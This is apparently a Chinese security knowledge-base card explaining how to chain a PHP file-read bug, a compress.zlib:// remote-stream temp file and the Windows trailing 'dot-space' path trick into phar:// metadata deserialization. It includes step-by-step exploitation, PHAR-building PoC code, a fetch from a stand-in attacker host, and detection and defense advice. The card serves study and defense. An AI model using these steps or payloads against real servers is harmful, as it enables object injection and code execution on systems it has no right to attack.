---
id: web-php-deserialization-zlib-temp-file-windows-trailing-dot-phar
title: 任意文件读 + compress.zlib 远程流落地临时文件 + Windows 末尾". "Trick 构造 phar:// 反序列化
type: scenario
domain: web
path: web/php/deserialization
technique: phar-deserialization-via-zlib-temp-file-windows-trailing-dot
tags:
- php
- phar
- deserialization
- compress.zlib
- temp-file
- windows
- arbitrary-file-read
- wrapper
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V992
  verified_at: '2026-11-21T18:01:30+08:00'
  notes: 已对照原文核对：任意文件读+compress.zlib 产生无后缀临时文件+phar 要求后缀+Windows 末尾点空格 Trick 均与原文及截图一致；原文未附端到端 PoC，卡片已在 PoC 说明中标注，属思路型卡片但各环节有截图或源码佐证；原文无受影响版本。
url: /docs/web/php/deserialization/web-php-deserialization-zlib-temp-file-windows-trailing-dot-phar/
draft: false
kb_aliases:
- compress.zlib 临时文件 phar 反序列化
- PHP 文件读漏洞新利用
- 无后缀临时文件 phar
- Windows 末尾点空格 phar 伪造后缀
- TMPDIR phpXXXXXX phar
---

## 一句话结论

当应用存在「路径可控的文件读取」（如 `file_get_contents($_GET['name'])`）时，可用 `compress.zlib://http://attacker/payload` 让 PHP 把远程流解压后写入临时目录的无后缀临时文件（内容即攻击者构造的 PHAR 字节），再配合目录列举拿到临时文件名，用 `phar://<tmp>/phpXXXXXX. `（文件名末尾加「点+空格」）绕过 phar 协议「必须有后缀」的检查——Windows 打开文件时会忽略末尾的点和空格，实际解析到那个无后缀临时文件，从而触发 PHAR metadata 反序列化，最终进入 POP 链。

## 原理

- **文件读点即 wrapper 入口**：`$filename = $_GET['name']; file_get_contents($filename);` 这类漏洞本身危害有限，但只要 PHP 允许使用 URL wrapper（`allow_url_fopen`），攻击者就能控制 stream scheme，把「读文件」变成「按任意 wrapper 打开资源」。
- **compress.zlib 会产生临时文件**：`compress.zlib://http://www.baidu.com` 这类远程 zlib 流不是纯流式转发，PHP 会先在临时目录创建 `php` + 随机串（无后缀）的临时文件承接数据（原文截图用 `putenv("TMPDIR=xxxxx")` 指定临时目录后 `fswatch` 观察到该临时文件出现）。关键是**临时文件内容与解压后的原始内容相同**：攻击者把「`GIF89a` stub + `__HALT_COMPILER();` + 恶意 metadata 的 PHAR」做 gzip 压缩后放在远端，`compress.zlib://` 解压落盘，临时文件里就是一份完整的 PHAR 文件（`GIF89a` 头用于伪造图片绕过上传/内容检查的变体）。
- **phar 协议对无后缀文件说不**：`phar://dir1/dir2/phar.phar/file1.txt` 形式下，phar 需要区分 archive 部分与内部路径，其 `phar_detect_phar_fname_ext` 会按 `.`、`/` 穷举扫描候选后缀并取第一次匹配结果解析；若归档文件名完全没有后缀，则无法被识别为 PHAR。
- **Windows 文件名末尾点/空格被忽略**：Windows 文件系统 API 会忽略路径末尾的 `.` 与空格，`C:\...\phpXXXXXX. ` 实际打开的是 `phpXXXXXX`。因此给无后缀的临时文件名后追加 `. `（点+空格）：phar 侧看到 `.` 后有一段「后缀」而通过检查，文件系统侧则解析回原名、打开真实临时文件。原文用 `file_get_contents("phar://./123. ")` 验证：报错信息里解析出的路径正好是 `C:\...\123`（无后缀原文件），证明 `. ` 在 phar 检查与实际打开之间被丢弃。
- **最终危害**：`phar://` 打开时（PHP < 8.0 默认行为）会对 manifest 中 metadata 做反序列化，攻击者控制的 metadata 对象进入应用类族的 `__destruct`/`__wakeup` 等魔术方法，形成 POP 链直至任意代码执行；即使目标无链，也是可控的对象注入原语。
- **为什么要「时间差」**：临时文件名随机、且请求结束后 PHP 会清理临时流，原文提出用大文件或协议拖长生命周期、并强调要「保留临时文件」——本质上需要利用列目录与打开之间的一段时间窗（Windows 上打开中的文件无法被删除，进一步帮助驻留；此点在原文只给了「并保留临时文件」的表述，未展开）。

## 触发条件

- 存在完全可控路径的文件读取点（`file_get_contents`/`readfile` 等会解析 wrapper 的函数），`allow_url_fopen` 开启，`compress.zlib` 与 `phar` wrapper 未被禁用；
- 目标运行在 **Windows**（依赖末尾点/空格被忽略的路径归一化行为）；
- 能列举临时目录、获得 `phpXXXXXX` 随机文件名（或目标 TMPDIR 可预测/可爆破）；
- 临时文件在利用时仍存在（时间窗内完成列举与 `phar://` 打开）；
- 目标 PHP 在打开 `phar://` 时反序列化 metadata（PHP < 8.0），且应用存在可用 gadget 类；否则退化为对象注入原语。

## 利用步骤

1. 在攻击者服务器上准备 payload：按原文代码生成 PHAR，stub 设为 `GIF89a<?php __HALT_COMPILER(); ?>`，`setMetadata()` 放入 gadget 对象，再用 gzip 压缩该 PHAR 文件（`compress.zlib://` 会解压，所以远端必须是压缩流；解压后的临时文件内容即原 PHAR）。
2. 向文件读点传入 `compress.zlib://http://attacker/exp.gz`，PHP 建立临时文件 `phpXXXXXX`（无后缀）承接解压内容；必要时结合大文件/慢协议延长生命周期。
3. 通过任意目录列举手段（同应用目录浏览、报错、其它 LFI 等）拿到临时目录中新建的 `phpXXXXXX` 文件名。
4. 向文件读点传入 `phar://<tmpdir>/phpXXXXXX. `（文件名后加一个点+一个空格）：phar 认为其带后缀而放行，Windows 实际打开无后缀临时文件，解析其中 manifest 并反序列化 metadata。
5. 触发 gadget 链；观察反序列化副作用/命令执行。

## PoC

```php
<?php
// 原文：生成带 GIF89a stub 的 PHAR（本地生成后 gzip 压缩放到远端）
class TestObject {
}
@unlink("phar.phar");
$phar = new Phar("phar.phar");
$phar->startBuffering();
$phar->setStub("GIF89a" . "<?php __HALT_COMPILER(); ?>"); // 增加 gif 文件头
$o = new TestObject();
$phar->setMetadata($o);                                   // 自定义 meta-data
$phar->addFromString("test.txt", "test");
$phar->stopBuffering();
```

```php
<?php
// 原文：control 临时目录并观察 compress.zlib 产生的临时文件
putenv("TMPDIR=xxxxx");
file_get_contents("compress.zlib://http://www.baidu.com");
// 实际攻击：远端换成 gzip 压缩的恶意 PHAR
// file_get_contents("compress.zlib://http://attacker/exp.gz");
```

```text
# 原文验证 Windows 末尾". "被忽略（123 为无后缀文件）
php > echo file_get_contents("phar://./123. ");
PHP Warning: ... failed to open stream: internal corruption of phar
"C:\...\123" (truncated entry) ...
# 最终触发
phar://<tmpdir>/phpXXXXXX. 
```

说明：原文为 2020 年思路文章，完整链路（列举临时文件→phar 打开）未附端到端 PoC/截图，各环节（临时文件产生、phar 的 `.`/`/` 后缀穷举源码、Windows `. ` 归一化）有截图佐证；同一思路见 Pwnhub 比赛 `imageConvent` 题。

## 变体与关联

- 变体临时文件来源：原文提及 `compress.zlib://` 之外还有「上传文件」「PHP_SESSION_UPLOAD_PROGRESS」产生的临时文件；前者需要临时文件带后缀或同样用 `. ` Trick，后者可写可控内容到 `sess_` 文件（有后缀，可直接 `phar://`），与 [[web-php-file-inclusion-session-upload-progress-lfi-shell]] 系同一原语的不同用途。
- 关联：[[web-php-deserialization-phar-prefix-wrapper-bypass]] 解决的是「过滤了 `phar://` 前缀」；本卡解决的是「无后缀临时文件无法被 phar 识别」，两者可叠加（如 `compress.zlib://phar://...` 与本卡的临时文件场景本质不同，勿混用）。
- 关联：[[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]] 同样利用 `/tmp/phpXXXXXX` 临时文件驻留，但目标是 include 执行而非 phar 反序列化。
- 边界：目标非 Windows 时 `. ` Trick 失效，需换成「能产生带后缀文件的 wrapper/上传」路径；PHP 8+ 不再自动反序列化 metadata；`phar`/`compress.zlib` wrapper 被 `stream_wrapper_unregister` 禁用；无法列举临时目录或时间窗太短。

## 检测与防御

- 检测：文件读参数出现 `compress.zlib://`、`phar://` 等 scheme 或文件名末尾的 `. ` 异常路径；临时目录出现 `phpXXXXXX` 且随请求激增；`phar` 解析异常日志（internal corruption of phar / truncated entry）；反序列化 gadget 类加载。
- 防御：文件读路径做白名单，禁止用户输入中的 scheme（先解码再检查 `://` 与 wrapper 名）；`stream_wrapper_unregister` 禁用 `phar`/`compress.zlib`，或设置 `allow_url_fopen=Off`、`open_basedir` 限定目录；升级 PHP 8+ 避免 metadata 自动反序列化；临时目录使用不可预测、随请求清理的 per-request 目录；对文件读取函数做统一封装并记录路径。
